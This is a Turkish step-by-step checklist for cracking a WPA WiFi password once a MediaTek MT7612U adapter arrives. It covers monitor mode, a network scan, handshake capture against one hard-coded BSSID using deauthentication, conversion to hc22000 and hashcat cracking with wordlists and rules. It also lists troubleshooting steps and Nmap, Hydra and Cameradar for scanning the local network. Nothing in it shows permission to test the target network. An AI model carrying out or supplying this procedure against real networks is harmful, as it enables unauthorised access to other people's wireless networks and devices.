# Adaptör Gelince — 6 Adım (PC)

**Hazır durum:** Ubuntu 24.04.5 · kernel 6.8.0-163 · RX 550 Rusticl 24.146 H/s · kelime listeleri tam · 7 script hazır.
**Adaptör:** sXs WiFi Pentest Twin — MediaTek MT7612U (1.600 TL, sxs.academy/urun/twin). Kernel 6.8'de `mt76x2u` gömülü → derleme yok.

## Adımlar (sırayla, tek komut)
```bash
# 1) Adaptör göründü mü (0e8d:7612 = MT7612U)
lsusb | grep -i -E '0e8d:7612|0cf3:9271|0bda:8812'

# 2) Arayüz adını gör (wlan0 / wlx...)
iw dev

# 3) Monitor moda al (script kendisi yapar)
bash ~/wifi-test/scripts/02-adapter.sh

# 4) Ağları tara (60 sn) — hedefin BSSID ve kanalını not et
bash ~/wifi-test/scripts/03-scan.sh wlan0mon

# 5) Handshake yakala (hedef BSSID + kanal yaz)
bash ~/wifi-test/scripts/04-capture.sh 4C:2E:FE:38:97:80 11 wlan0mon
#    → ~/wifi-test/captures/hs-*.cap oluşmalı

# 6) .cap → .hc22000 → kır
bash ~/wifi-test/scripts/05-convert.sh ~/wifi-test/captures/hs-*.cap
bash ~/wifi-test/scripts/06-crack.sh ~/wifi-test/hs/<ad>.hc22000
```

## Başarı kontrol noktaları
| Aşama | Başarılıysa ne görürsün |
|---|---|
| 1 | `0e8d:7612 MediaTek Inc.` satırı |
| 3 | `Monitoring enabled`, `aireplay-ng --test` → **Injection is working!** |
| 4 | Tabloda SSID + BSSID + kanal |
| 5 | `WPA handshake: <BSSID>` yazısı + `.cap` dosyası |
| 6 | `05-convert` → `✓ Oluştu: ...hc22000` |
| 7 | `06-crack` → `Recovered.......: <şifre>` |

## Takılma durumları
| Sorun | Çözüm |
|---|---|
| `lsusb` adaptörü göstermiyor | başka USB porta tak, `dmesg | tail -20` bak |
| `aireplay-ng --test` → injection yok | adaptörü iade et (15 gün hakkın var, aynı gün WhatsApp: 0850 840 87 59) |
| Handshake gelmiyor | modeme yaklaş, 04-capture tekrar; `--deauth 5` yerine `--deauth 15` dene |
| `06-crack` 0 sonuç | şifre listede yok; Türkçe listeyi de dene (`/opt/wordlists/turkce.txt`) veya kural ekle (`-r /usr/share/hashcat/rules/best64.rule`) |
| Monitor sonrası internet gidiyor | bu normal (kablolu ağ çalışır); bittiğinde `bash ~/wifi-test/scripts/07-cleanup.sh` |

## İade riski (önemli)
Satıcı "kullanım sonrası iade yok" diyor. O yüzden **kutuyu açarken video çek**, ilk 15 gün içinde adım 1–4'ü test et, injection çalışmazsa aynı gün ara.

## Adaptör gelmeden bugün
- Modem portları + ağ cihazları: `pc-asistan-prompt.md` (asistana yapıştır) veya içindeki 5 komut.
- Tablet: StrykerOSS → Local Network / Nmap (`192.168.1.0/24`) / Wordlists / Hydra / Cameradar.
